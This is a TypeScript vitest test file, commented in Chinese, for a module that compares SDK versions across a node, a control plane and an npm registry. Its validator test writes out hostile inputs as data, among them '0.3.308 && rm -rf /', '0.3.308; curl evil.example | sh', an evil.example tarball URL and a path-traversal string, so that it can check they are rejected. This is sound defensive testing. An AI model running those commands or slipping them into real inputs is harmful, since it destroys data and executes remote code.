import { describe, it, expect } from 'vitest'

import {
  binSourceWarning,
  compareVersions,
  nodeSyncVerdict,
  isExactVersion,
  parseVersion,
  upstreamVerdict,
  type NodeSyncInput
} from './harness-version'

/**
 * 测试数据刻意用**真实的那一对**:2026-10-22 当天,节点是 0.3.245、控制面是 0.3.308。
 * 这个功能存在的理由就是那次事故,拿假版本号测等于把靶子挪开。
 */
const NODE_REAL = '0.3.245'
const CONTROL_REAL = '0.3.308'

/** 一致态的基线输入 —— 每条用例从它出发只改一格,免得改了两处还以为在测一处。 */
const inSync: NodeSyncInput = { sdkOnDisk: CONTROL_REAL, sdkAtBoot: CONTROL_REAL, control: CONTROL_REAL }

describe('isExactVersion —— 唯一一道安全闸', () => {
  it('只认三段数字', () => {
    expect(isExactVersion('0.3.308')).toBe(true)
    expect(isExactVersion('10.20.30')).toBe(true)
  })

  it('★ 一切不长成 1.2.3 的都拒 —— 这是在挡任意代码执行,不是在挑剔格式', () => {
    // `npm install <包名>@<spec>` 的 spec 可以是 tarball / git / file:,而装包会跑 install
    // 脚本。包名是写死的,spec 这一半放行任意串就等于让节点下载并执行任意东西。
    for (const evil of [
      'https://evil.example/x.tgz',
      'github:someone/repo',
      'file:../../../tmp/evil',
      'git+ssh://git@evil.example/x.git',
      '0.3.308 && rm -rf /',
      '0.3.308; curl evil.example | sh',
      '../../../etc/passwd',
      // 下面这些不是攻击,是**刻意不放行**的合法 npm 写法:要支持是另开一条、另写闸,
      // 不是在这个正则上松一个口。
      'latest',
      '^0.3.308',
      '~0.3.308',
      '0.3.308-beta.1',
      '0.3',
      '',
      '  0.3.308  ',
      null,
      undefined,
      308,
      { version: '0.3.308' }
    ]) {
      expect(isExactVersion(evil), String(evil)).toBe(false)
    }
  })
})

describe('parseVersion / compareVersions', () => {
  it('认不出的一律回 null,**不是** 0 —— 回 0 会让"读不出版本"变成"版本相同"', () => {
    for (const junk of [null, undefined, '', '   ', 'latest', 'v1', '1.2', 'abc.def.ghi']) {
      expect(parseVersion(junk as string | null | undefined)).toBeNull()
    }
    // 这一条是上面那句话的直接断言:任何一边认不出,比较结果必须是 null 而不是 0。
    expect(compareVersions(null, CONTROL_REAL)).toBeNull()
    expect(compareVersions(CONTROL_REAL, 'latest')).toBeNull()
    expect(compareVersions(null, null)).toBeNull()
  })

  it('按三段数字比,不是字典序', () => {
    // 字典序会把 '0.3.99' 排在 '0.3.308' 后面(字符 '9' > '3'),这条就是钉那个坑的。
    expect(compareVersions('0.3.99', '0.3.308')).toBeLessThan(0)
    expect(compareVersions(NODE_REAL, CONTROL_REAL)).toBeLessThan(0)
    expect(compareVersions(CONTROL_REAL, NODE_REAL)).toBeGreaterThan(0)
    expect(compareVersions(CONTROL_REAL, CONTROL_REAL)).toBe(0)
    // 后缀不参与比较,但不该让解析失败。
    expect(compareVersions('0.3.308-beta.1', '0.3.308')).toBe(0)
  })
})

describe('nodeSyncVerdict —— 优先级就是语义', () => {
  it('① 读不出来必须是 unknown,**绝不允许退成 match**', () => {
    // 这是整个功能最坏的失效:说"已是最新"会让人停止检查,而真相是读不到。
    const cases: Array<[string, NodeSyncInput]> = [
      ['节点磁盘版本读不到', { ...inSync, sdkOnDisk: null }],
      ['节点启动版本读不到', { ...inSync, sdkAtBoot: null }],
      ['控制面版本读不到', { ...inSync, control: null }],
      ['版本号格式认不出', { sdkOnDisk: 'latest', sdkAtBoot: 'latest', control: CONTROL_REAL }]
    ]
    for (const [name, input] of cases) {
      const v = nodeSyncVerdict(input)
      expect(v.kind, name).toBe('unknown')
      // `why` 是给人看的下一步,不能是空串。
      expect(v.kind === 'unknown' && v.why.length > 0, name).toBe(true)
    }
  })

  it('① 节点读不到 和 控制面读不到 要说成两句话 —— 下一步不同', () => {
    const nodeSide = nodeSyncVerdict({ ...inSync, sdkOnDisk: null })
    const ctrlSide = nodeSyncVerdict({ ...inSync, control: null })
    expect(nodeSide.kind).toBe('unknown')
    expect(ctrlSide.kind).toBe('unknown')
    expect(nodeSide.kind === 'unknown' && ctrlSide.kind === 'unknown').toBe(true)
    if (nodeSide.kind === 'unknown' && ctrlSide.kind === 'unknown') {
      expect(nodeSide.why).not.toBe(ctrlSide.why)
      // 钉**语义**不钉文案:这两句话要能让人认出该去看哪一头 —— 去 ssh 那台节点,
      // 还是看这台机器自己装的。文案随便改,但"说得出是哪边"不能丢。
      //
      // ★ 为什么要多这两句:量过(2026-10-22)。`nodeSyncVerdict` 里那道 `drift === null`
      //   的冗余闸加上之后,把 ① 整段删掉**10 条全绿** —— 正确性被冗余闸兜住了,
      //   ① 退化成纯文案优化,于是没有任何断言拦得住它被删。补上这两句之后才拦得住。
      expect(nodeSide.why).toContain('节点')
      expect(ctrlSide.why).toContain('控制面')
    }
  })

  it('② 装完新版但没重启,要能认出来(最常见的那个真实场景)', () => {
    // 装完之后磁盘上是 0.3.308 = 控制面,而进程里跑的还是 0.3.245,一行新代码都没生效。
    //
    // ⚠️ **这条不验优先级**,别被它的位置骗了。量过:把 needs-restart 整段原样搬到
    //    behind/ahead 之后,这条**照样绿** —— 因为那种摆法下 `cmp === 0` 不会提前 return,
    //    照样落得到 needs-restart。它验的是"这个结论产得出来",守优先级的是下面那条。
    const v = nodeSyncVerdict({ sdkOnDisk: CONTROL_REAL, sdkAtBoot: NODE_REAL, control: CONTROL_REAL })
    expect(v.kind).toBe('needs-restart')
    if (v.kind === 'needs-restart') {
      expect(v.onDisk).toBe(CONTROL_REAL)
      expect(v.atBoot).toBe(NODE_REAL)
    }
  })

  it('② ★ 磁盘版本和控制面也不一致时,仍然先说重启 —— 这条才守优先级', () => {
    // 装了个更旧的版本(或者装到一半),三个数两两都不等。该做的事仍然是重启,
    // 不是"再装一次" —— 装第二次就是两个 npm 并发写同一个 node_modules。
    //
    // ★ 变异验证(2026-10-22 真跑):把 needs-restart 那段**原样**搬到 behind/ahead 之后,
    //   10 条里只有这一条翻红。所以整个优先级设计的分辨力全压在它身上,别删。
    const v = nodeSyncVerdict({ sdkOnDisk: NODE_REAL, sdkAtBoot: '0.3.200', control: CONTROL_REAL })
    expect(v.kind).toBe('needs-restart')
  })

  it('③ 真落后 → behind,带上两个数', () => {
    // 2026-10-22 当天的真实状态。
    const v = nodeSyncVerdict({ sdkOnDisk: NODE_REAL, sdkAtBoot: NODE_REAL, control: CONTROL_REAL })
    expect(v.kind).toBe('behind')
    if (v.kind === 'behind') {
      expect(v.node).toBe(NODE_REAL)
      expect(v.control).toBe(CONTROL_REAL)
    }
  })

  it('③ 节点比控制面新也要说出来,不能当成一致', () => {
    // 这个方向真会发生:节点单独升过,而控制面还没打包。闷掉的话,"两边不一致"
    // 这件事只有一半能被看见。
    const v = nodeSyncVerdict({ sdkOnDisk: CONTROL_REAL, sdkAtBoot: CONTROL_REAL, control: NODE_REAL })
    expect(v.kind).toBe('ahead')
  })

  it('④ 三个数全相等才是 match', () => {
    const v = nodeSyncVerdict(inSync)
    expect(v.kind).toBe('match')
    if (v.kind === 'match') expect(v.version).toBe(CONTROL_REAL)
  })
})

describe('upstreamVerdict —— 第二格', () => {
  it('registry 更新 → upgradable,带上两个数', () => {
    const v = upstreamVerdict({ node: NODE_REAL, latest: CONTROL_REAL })
    expect(v.kind).toBe('upgradable')
    if (v.kind === 'upgradable') {
      expect(v.node).toBe(NODE_REAL)
      expect(v.latest).toBe(CONTROL_REAL)
    }
  })

  it('一样 → current', () => {
    const v = upstreamVerdict({ node: CONTROL_REAL, latest: CONTROL_REAL })
    expect(v.kind).toBe('current')
    if (v.kind === 'current') expect(v.version).toBe(CONTROL_REAL)
  })

  it('★ 节点比 registry 还新 → ahead,**不许报成 current**', () => {
    // 这不是假想:节点走的是 npmmirror 镜像(2026-10-22 实测 `npm config get registry`
    // = https://registry.npmmirror.com)。镜像滞后于官方的那段时间里就是这个形状。
    // 报成 current("已是最新")的话,那句话字面上也不算错 —— 但它把
    // "这个 registry 已经追不上你了"这件唯一值得说的事盖掉了。
    const v = upstreamVerdict({ node: CONTROL_REAL, latest: NODE_REAL })
    expect(v.kind).toBe('ahead')
    if (v.kind === 'ahead') {
      expect(v.node).toBe(CONTROL_REAL)
      expect(v.latest).toBe(NODE_REAL)
    }
  })

  it('问不到 latest → unknown,而且用节点给的原话', () => {
    // 节点知道的比判据多(网不通 / 包名不对 / 压根没装 npm),别在这儿另编一句盖掉它。
    const v = upstreamVerdict({ node: NODE_REAL, latest: null, error: 'ENOTFOUND registry.npmmirror.com' })
    expect(v.kind).toBe('unknown')
    expect(v.kind === 'unknown' && v.why).toContain('ENOTFOUND')
  })

  it('问不到 latest 且节点没给原话 —— 仍然要有一句非空的话', () => {
    for (const error of [null, undefined, '   ']) {
      const v = upstreamVerdict({ node: NODE_REAL, latest: null, error })
      expect(v.kind).toBe('unknown')
      expect(v.kind === 'unknown' && v.why.trim().length > 0).toBe(true)
    }
  })

  it('读不出节点版本 → unknown,**绝不退成 current**', () => {
    const v = upstreamVerdict({ node: null, latest: CONTROL_REAL })
    expect(v.kind).toBe('unknown')
    // 和第一格同一条:"读不到"被说成"已是最新"会让人停止检查。
    expect(v.kind === 'unknown' && v.why).toContain('节点')
  })
})

describe('binSourceWarning —— 和版本比对无关的另一件事', () => {
  it("只有 'path' 警告;'bundled' / 'fallback' 不是事故", () => {
    // 'path' 就是 2026-10-22 那次:平台包全 UNMET,静默回落到 PATH 上另一份恰好同版本的
    // claude —— 所有版本号读数都正常,只有这一格能看出不对。
    expect(binSourceWarning('path')).not.toBeNull()
    expect(binSourceWarning('bundled')).toBeNull()
    // 'fallback' 是设计里的兜底路径(已知安装位置),警告它等于天天喊狼来了。
    expect(binSourceWarning('fallback')).toBeNull()
  })
})
